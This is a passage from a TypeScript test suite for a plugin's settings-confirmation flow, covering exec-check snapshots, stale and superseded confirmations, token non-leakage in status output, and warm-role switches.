  assert.equal(host.harness.registrations.experimental_publishedRpcMethods.some(
    (method) => JSON.stringify(method).includes("SettingConfirm"),
  ), false);
  const status = await host.harness.runCli(["status", "--json"]);
  assert.doesNotMatch(JSON.stringify([status, store.listEvents("setting.confirmed"), sends, pushes, host.harness.logEntries]),
    new RegExp(item.confirmToken));

  await host.harness.setSettings({ workerPool: JSON.stringify({ enabled: false, nodes: [], logLevel: "info" }) });
  await flush();
  const second = await settingChange(host.harness, setting);
  const secondCard = criticalSettingCards(host.harness)[0]!;
  host.harness.submitInteraction(secondCard.id, { action: "revert" });
  await flush();
  assert.equal(lastRefusal().via, "thread-card");
  assert.equal(store.getSettingConfirmation(second.id)?.state, "pending");
  listFails = true;
  assert.deepEqual(await decideSettingChange(host.harness, second, "revert"), { ok: true });
  assert.equal(JSON.parse(store.listEvents("setting.confirmed").at(-1)!.payload).activeAgentTurns, null);
  assert.equal((await getSettings()).workerPool, updated);
  await host.harness.dispose();
});

test("PLUG-556: migration and per-key exec snapshots survive two separate edits; accept only closes the selected key", async () => {
  const firstRelease = JSON.stringify({ defaults: { checks: ["echo demo-a", "echo demo-b"] } });
  const { host, store } = await createGuardHost({
    settings: { release: firstRelease },
    preSeedStore: (db) => {
      db.metaSet("exec-settings-changes", JSON.stringify([{ key: "defaults:checks[2]", prev: "old", next: "" }]));
    },
  });
  assert.equal((await settingChange(host.harness, "defaults:checks[2]")).oldDisplay, "");
  await host.harness.setSettings({ release: JSON.stringify({ defaults: { checks: ["echo demo-a2", "echo demo-b"] } }) });
  await host.harness.setSettings({ release: JSON.stringify({ defaults: { checks: ["echo demo-a2", "echo demo-b2"] } }) });
  await flush();

  const pending = store.pendingSettingConfirmations();
  assert.equal(pending.length, 3);
  assert.ok(pending.every((row) => row.kind === "exec" && row.old_display === "" && row.new_display === ""));
  const status = async () => JSON.parse((await host.harness.runCli(["status", "--json"])).stdout).execSettingsChanges;
  assert.deepEqual(await status(), pending.map((row) => ({ key: row.setting, prev: row.old_hash, next: row.new_hash })));
  const items = await listSettingChanges(host.harness);
  assert.doesNotMatch(JSON.stringify([await status(), host.harness.pendingInteractions, items]), /echo demo-/);
  const first = items.find((item) => item.setting === "defaults:checks[0]")!;
  assert.deepEqual(await decideSettingChange(host.harness, first, "accept"), { ok: true });
  assert.deepEqual((await status()).map((item: { key: string }) => item.key), ["defaults:checks[2]", "defaults:checks[1]"]);

  const second = items.find((item) => item.setting === "defaults:checks[1]")!;
  const reloaded = await host.harness.reload((bb) => createPlugin(bb, { bbCli: makeFakeCli(), cmd: createCmd() }).then(() => {}));
  await assert.rejects(() => decideSettingChange(reloaded.harness, second, "accept"), { code: "forbidden" });
  const reloadedItems = await listSettingChanges(reloaded.harness);
  assert.deepEqual(reloadedItems.map((item) => item.setting), ["defaults:checks[2]", "defaults:checks[1]"]);
  await reloaded.harness.dispose();
});

test("PLUG-556: a later menu change makes an otherwise valid confirmation stale", async () => {
  const { host, store, getSettings } = await createGuardHost({ settings: { approvalMode: "manual" } });
  await host.harness.setSettings({ approvalMode: "auto" });
  const item = await settingChange(host.harness, "approvalMode");
  await host.harness.callRpc("setProjectApprovalMode", { mode: "manual" });
  assert.equal((await getSettings()).approvalMode, "manual");
  assert.deepEqual(await decideSettingChange(host.harness, item, "revert"), { ok: false, reason: "stale" });
  assert.equal(store.getSettingConfirmation(item.id)?.state, "stale");
  assert.equal(store.listEvents("setting.card_stale").length, 1);
  assert.equal(store.listEvents("setting.confirmed").length, 0);
  await host.harness.dispose();
});

test("PLUG-556: superseded row at resolveSettingConfirmation responds stale without setting.confirmed", async () => {
  // (a) Non-projectConfigs revert superseded concurrently during experimental_set
  {
    let supersedeOnRevert = false;
    const { host, store, sends } = await createGuardHost({
      settings: { approvalMode: "manual" },
      onExperimentalSet: (_patch, dbStore) => {
        if (!supersedeOnRevert) return;
        supersedeOnRevert = false;
        dbStore.recordSettingConfirmation({
          kind: "critical",
          setting: "approvalMode",
          revision: 0,
          oldDisplay: "auto",
          newDisplay: "strict",
          oldHash: "old-concurrent",
          newHash: "new-concurrent",
          at: Date.now(),
        });
      },
    });
    await host.harness.setSettings({ approvalMode: "auto" });
    await flush();
    const item = await settingChange(host.harness, "approvalMode");
    sends.length = 0;
    supersedeOnRevert = true;

    const res = await decideSettingChange(host.harness, item, "revert");
    assert.deepEqual(res, { ok: false, reason: "stale" });
    assert.equal(store.getSettingConfirmation(item.id)?.state, "superseded");
    assert.equal(store.listEvents("setting.confirmed").length, 0);
    assert.equal(store.listEvents("setting.card_stale").length, 1);
    assert.equal(sends.length, 0);
    await host.harness.dispose();
  }

  // (b) Keep superseded right before resolveSettingConfirmation -> stale, no setting.confirmed
  {
    const initialPool = JSON.stringify({ enabled: false, nodes: [] });
    const nextPool = JSON.stringify({ enabled: true, nodes: [] });
    const { host, store, sends } = await createGuardHost({
      settings: { workerPool: initialPool },
    });
    await host.harness.setSettings({ workerPool: nextPool });
    await flush();
    const item = await settingChange(host.harness, "workerPool");
    sends.length = 0;

    // Supersede the pending row right when keep writes accepted meta (before confirmed() runs)
    const db = host.bb.storage.database();
    db.exec(`
      CREATE TRIGGER test_supersede_on_keep
      AFTER INSERT ON plugin_meta
      WHEN NEW.key = 'workerpool_accepted:workerPool'
      BEGIN
        UPDATE setting_confirmations
        SET state = 'superseded', resolved_at = 1
        WHERE id = ${item.id} AND state = 'pending';
      END;
    `);
    db.exec(`
      CREATE TRIGGER test_supersede_on_keep_upd
      AFTER UPDATE ON plugin_meta
      WHEN NEW.key = 'workerpool_accepted:workerPool'
      BEGIN
        UPDATE setting_confirmations
        SET state = 'superseded', resolved_at = 1
        WHERE id = ${item.id} AND state = 'pending';
      END;
    `);

    const res = await decideSettingChange(host.harness, item, "keep");
    assert.deepEqual(res, { ok: false, reason: "stale" });
    assert.equal(store.getSettingConfirmation(item.id)?.state, "superseded");
    assert.equal(store.listEvents("setting.confirmed").length, 0);
    assert.equal(store.listEvents("setting.card_stale").length, 1);
    assert.equal(sends.length, 0);
    await host.harness.dispose();
  }
});

// ── PLUG-568 (§36.2а п.6–7; §36.12 тест 51 «status», «Не критическая настройка»,
// «Выключение между проходами»; замечания ревью спеки 3–5) ─────────────────

test("PLUG-568: warm* switches are plain booleans — no card, no confirmation row, live in status (warmRoles and «warming» line)", async () => {
  const WARM_KEYS = ["warmOrchestrator", "warmArchitect", "warmExecutor", "warmAuditor", "warmResearcher", "warmNoRole"];
  const { host, store, getSettings } = await createGuardHost({
    settings: { language: "en", keepAlive: JSON.stringify({ enabled: true }) },
  });
  await flush();
  const status = async () => {
    const json = JSON.parse((await host.harness.runCli(["status", "--json"])).stdout).keepAlive;
    const text = (await host.harness.runCli(["status"])).stdout;
    return { json, text };
  };

  // Defaults from the code: orchestrator and architect only.
  const settings = await getSettings();
  assert.deepEqual(WARM_KEYS.map((k) => settings[k]), [true, true, false, false, false, false]);
  let s = await status();
  assert.deepEqual(s.json.warmRoles, ["orchestrator", "architect"]);
  assert.match(s.text, /^ {2}warming: orchestrator, architect$/m);

  // Every switch changed outside the menu: no orchestrator-settings-alert card,
  // no pending confirmation row, no setting.changed event.
  await host.harness.setSettings(Object.fromEntries(WARM_KEYS.map((k) => [k, false])));
  await flush();
  assert.equal(criticalSettingCards(host.harness).length, 0);
  assert.equal(
    host.harness.pendingInteractions.filter((card) => card.rendererId === "orchestrator-settings-alert").length,
    0,
  );
  assert.deepEqual(store.pendingSettingConfirmations(), []);
  assert.equal(store.listEvents("setting.changed").length, 0);
  s = await status();
  assert.deepEqual(s.json.warmRoles, []);
  assert.match(s.text, /^ {2}warming: nobody$/m);

  // warmNoRole on → «no role» at the end of the line, "none" in JSON (review remark 4: English label).
  await host.harness.setSettings({ warmOrchestrator: true, warmNoRole: true });
  await flush();
  s = await status();
  assert.deepEqual(s.json.warmRoles, ["orchestrator", "none"]);
  assert.match(s.text, /^ {2}warming: orchestrator, no role$/m);

  // (Non-boolean values are refused by the BB settings host; the fallback to the
  // table default is covered by the keepalive unit test.)
  await host.harness.setSettings({ warmArchitect: true, warmNoRole: false });
  await flush();
  assert.deepEqual((await status()).json.warmRoles, ["orchestrator", "architect"]);

  // Review remark 3: keepAlive off → nobody is warmed whatever the switches say;
  // JSON warmRoles still follows the switches.
  // A leftover keepalive row keeps the block visible while keepAlive is off.
  store.keepAliveUpsert({ thread_id: "thr_example1", role: "orchestrator", mode: "warm", profile_key: null }, Date.now());
  await host.harness.setSettings({ keepAlive: JSON.stringify({ enabled: false }) });
  await flush();
  s = await status();
  assert.equal(s.json.enabled, false);
  assert.deepEqual(s.json.warmRoles, ["orchestrator", "architect"]);
  assert.match(s.text, /^ {2}warming: nobody \(keepAlive is off\)$/m);
  assert.doesNotMatch(s.text, /warming: orchestrator/);
  assert.equal(criticalSettingCards(host.harness).filter((c) => String((c.payload as { setting?: string }).setting).startsWith("warm")).length, 0);
  await host.harness.dispose();
});
